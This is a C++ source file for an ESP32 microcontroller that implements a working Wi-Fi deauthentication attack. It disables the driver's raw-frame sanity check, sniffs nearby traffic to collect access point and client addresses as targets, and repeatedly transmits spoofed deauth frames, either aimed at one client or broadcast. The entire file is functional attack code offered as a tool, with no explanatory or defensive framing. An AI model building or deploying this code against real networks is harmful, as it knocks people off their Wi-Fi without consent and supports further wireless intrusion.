#include "deauth.h"
#include <WiFi.h>
#include <esp_wifi.h>
#include <string.h>

// ------------------------------------------------------------------
// Override: always tell the driver "this frame is fine"
// (works because patch_libnet80211.py weakens the SDK symbol)
// ------------------------------------------------------------------
extern "C" int ieee80211_raw_frame_sanity_check(int32_t, int32_t, int32_t) {
  return 0;
}

// ------------------------------------------------------------------
// Tunables
// ------------------------------------------------------------------
#define DEAUTH_MAX_TARGETS     16
#define DEAUTH_BURST           16
#define DEAUTH_BURST_INTERVAL  100   // ms between bursts
#define DEAUTH_HOP_INTERVAL    180   // ms between channel hops
#define DEAUTH_PRUNE_INTERVAL  1000  // ms between stale-target sweeps
#define DEAUTH_TARGET_TTL      15000 // ms before a target is removed
#define DEAUTH_REASON_COUNT    5

// ------------------------------------------------------------------
// Internal state
// ------------------------------------------------------------------
struct DTarget {
  uint8_t bssid[6];
  uint8_t station[6];
  int rssi;
  int channel;
  unsigned long lastSeen;
  bool active;
};

static DTarget   sTargets[DEAUTH_MAX_TARGETS];
static int       sCount       = 0;
static int       sSelected    = 0;
static bool      sScanning    = false;
static bool      sAttacking   = false;
static bool      sBroadcast   = false;
static int       sReasonIdx   = 4;
static uint32_t  sSent        = 0;

static unsigned long sLastHop   = 0;
static unsigned long sLastBurst = 0;
static unsigned long sLastPrune = 0;
static uint8_t       sHopCh     = 1;

static portMUX_TYPE sMux = portMUX_INITIALIZER_UNLOCKED;
static void (*sUiCb)(void) = nullptr;

static const uint16_t REASON_VALUES[DEAUTH_REASON_COUNT] = {
  0x0001, 0x0002, 0x0003, 0x0004, 0x0007
};
static const char* REASON_NAMES[DEAUTH_REASON_COUNT] = {
  "Unspecified", "Auth expired", "Deauth leave", "Idle timeout", "Class3 frame"
};

// 26-byte deauth frame (IEEE 802.11 management frame)
typedef struct {
  uint8_t  fc[2]      = {0xC0, 0x00};
  uint8_t  dur[2]     = {0x00, 0x00};
  uint8_t  station[6];
  uint8_t  sender[6];
  uint8_t  ap[6];
  uint8_t  seq[2]     = {0x00, 0x00};
  uint16_t reason     = 0x0007;
} DFrame;
static DFrame sFrame;

// ------------------------------------------------------------------
// Helpers
// ------------------------------------------------------------------
static void macStr(const uint8_t* m, char* out) {
  snprintf(out, 18, "%02X:%02X:%02X:%02X:%02X:%02X",
           m[0], m[1], m[2], m[3], m[4], m[5]);
}

static void registerTarget(const uint8_t* bssid,
                           const uint8_t* station,
                           int rssi, int ch) {
  bool added = false;
  portENTER_CRITICAL(&sMux);
  for (int i = 0; i < sCount; i++) {
    if (sTargets[i].active &&
        memcmp(sTargets[i].bssid,   bssid,   6) == 0 &&
        memcmp(sTargets[i].station, station, 6) == 0) {
      sTargets[i].rssi      = rssi;
      sTargets[i].channel   = ch;
      sTargets[i].lastSeen  = millis();
      portEXIT_CRITICAL(&sMux);
      return;
    }
  }
  if (sCount < DEAUTH_MAX_TARGETS) {
    memcpy(sTargets[sCount].bssid,   bssid,   6);
    memcpy(sTargets[sCount].station, station, 6);
    sTargets[sCount].rssi     = rssi;
    sTargets[sCount].channel  = ch;
    sTargets[sCount].lastSeen = millis();
    sTargets[sCount].active   = true;
    sCount++;
    added = true;
  }
  portEXIT_CRITICAL(&sMux);
  if (added && sUiCb) sUiCb();
}

// ------------------------------------------------------------------
// Sniffer callback (runs in Wi-Fi task — keep it fast)
// ------------------------------------------------------------------
static void snifferCb(void* buf, wifi_promiscuous_pkt_type_t type) {
  if (type != WIFI_PKT_MGMT && type != WIFI_PKT_DATA) return;
  const wifi_promiscuous_pkt_t* pkt = (const wifi_promiscuous_pkt_t*)buf;
  if (pkt->rx_ctrl.sig_len < 24) return;
  const uint8_t* p = pkt->payload;

  // Probe request: addr2 = client
  if (p[0] == 0x40) {
    static const uint8_t wild[6] = {0xFF,0xFF,0xFF,0xFF,0xFF,0xFF};
    registerTarget(wild, &p[10], pkt->rx_ctrl.rssi, pkt->rx_ctrl.channel);
    return;
  }

  // Data frame: use ToDS/FromDS bits to know who is client, who is AP
  uint8_t fc1 = p[1];
  bool toDS   = fc1 & 0x01;
  bool fromDS = fc1 & 0x02;
  if (toDS && !fromDS) {
    registerTarget(&p[4],  &p[10], pkt->rx_ctrl.rssi, pkt->rx_ctrl.channel);
  } else if (!toDS && fromDS) {
    registerTarget(&p[10], &p[4],  pkt->rx_ctrl.rssi, pkt->rx_ctrl.channel);
  }
}

// ------------------------------------------------------------------
// Public API
// ------------------------------------------------------------------
void deauthInit() { sUiCb = nullptr; }
void deauthSetUiCallback(void (*cb)(void)) { sUiCb = cb; }

void deauthClearTargets() {
  portENTER_CRITICAL(&sMux);
  sCount = 0;
  sSelected = 0;
  portEXIT_CRITICAL(&sMux);
}

bool deauthStartScan() {
  if (sScanning) return true;
  WiFi.persistent(false);
  if (WiFi.getMode() == WIFI_MODE_NULL) WiFi.mode(WIFI_STA);
  WiFi.disconnect(false, false);
  deauthClearTargets();

  sHopCh     = 1;
  sLastHop   = millis();
  sLastPrune = millis();
  sScanning  = true;

  esp_wifi_set_promiscuous_rx_cb(&snifferCb);
  wifi_promiscuous_filter_t f = {};
  f.filter_mask = WIFI_PROMIS_FILTER_MASK_MGMT | WIFI_PROMIS_FILTER_MASK_DATA;
  esp_wifi_set_promiscuous_filter(&f);
  esp_wifi_set_promiscuous(true);
  esp_wifi_set_channel(1, WIFI_SECOND_CHAN_NONE);
  return true;
}

void deauthStopScan() {
  if (!sScanning) return;
  esp_wifi_set_promiscuous(false);
  sScanning = false;
}

void deauthStartAttack(uint8_t reasonIdx) {
  if (sCount == 0) return;
  sReasonIdx = reasonIdx % DEAUTH_REASON_COUNT;
  deauthStopScan();
  sAttacking = true;
  sSent = 0;
  sLastBurst = millis();
}

void deauthStopAttack() {
  sAttacking = false;
}

static void sendBurst() {
  if (sCount == 0) return;
  if (sSelected >= sCount) sSelected = 0;

  DTarget& t = sTargets[sSelected];
  memcpy(sFrame.ap,     t.bssid, 6);
  memcpy(sFrame.sender, t.bssid, 6);
  if (sBroadcast) {
    static const uint8_t b[6] = {0xFF,0xFF,0xFF,0xFF,0xFF,0xFF};
    memcpy(sFrame.station, b, 6);
  } else {
    memcpy(sFrame.station, t.station, 6);
  }
  sFrame.reason = REASON_VALUES[sReasonIdx];

  esp_wifi_set_channel(t.channel, WIFI_SECOND_CHAN_NONE);
  for (int i = 0; i < DEAUTH_BURST; i++) {
    esp_wifi_80211_tx(WIFI_IF_STA, &sFrame, sizeof(sFrame), false);
    delay(1);
  }
  sSent += DEAUTH_BURST;
}

void deauthPoll() {
  unsigned long now = millis();

  if (sScanning) {
    if (now - sLastHop >= DEAUTH_HOP_INTERVAL) {
      sLastHop = now;
      sHopCh = (sHopCh % 13) + 1;
      esp_wifi_set_channel(sHopCh, WIFI_SECOND_CHAN_NONE);
    }
    if (now - sLastPrune >= DEAUTH_PRUNE_INTERVAL) {
      sLastPrune = now;
      portENTER_CRITICAL(&sMux);
      for (int i = 0; i < sCount; i++) {
        if (now - sTargets[i].lastSeen > DEAUTH_TARGET_TTL) {
          for (int j = i; j < sCount - 1; j++) sTargets[j] = sTargets[j + 1];
          sCount--;
          i--;
        }
      }
      portEXIT_CRITICAL(&sMux);
      if (sUiCb) sUiCb();
    }
  }

  if (sAttacking && now - sLastBurst >= DEAUTH_BURST_INTERVAL) {
    sLastBurst = now;
    sendBurst();
    if (sUiCb) sUiCb();
  }
}

// ---- Getters ----
bool deauthIsScanning()    { return sScanning; }
bool deauthIsAttacking()   { return sAttacking; }
int  deauthTargetCount()   { return sCount; }
int  deauthSelectedIndex() { return sSelected; }
void deauthSelect(int i)   { if (i >= 0 && i < sCount) sSelected = i; }
bool deauthIsBroadcast()   { return sBroadcast; }
void deauthSetBroadcast(bool b) { sBroadcast = b; }
int  deauthReasonIndex()   { return sReasonIdx; }
void deauthNextReason()    { sReasonIdx = (sReasonIdx + 1) % DEAUTH_REASON_COUNT; }
uint32_t deauthSentCount() { return sSent; }
const char* deauthReasonName(int i) {
  if (i < 0 || i >= DEAUTH_REASON_COUNT) return "?";
  return REASON_NAMES[i];
}

String deauthTargetBssidStr(int i) {
  if (i < 0 || i >= sCount) return "";
  char b[18]; macStr(sTargets[i].bssid, b); return String(b);
}
String deauthTargetClientStr(int i) {
  if (i < 0 || i >= sCount) return "";
  if (sBroadcast) return "BROADCAST";
  char b[18]; macStr(sTargets[i].station, b); return String(b);
}
int deauthTargetRssi(int i)    { return (i >= 0 && i < sCount) ? sTargets[i].rssi    : -100; }
int deauthTargetChannel(int i) { return (i >= 0 && i < sCount) ? sTargets[i].channel : 1;    }

uint16_t deauthRssiColor(int rssi) {
  if (rssi >= -60) return 0x07E0;
  if (rssi >= -80) return 0xFFE0;
  return 0xF800;
}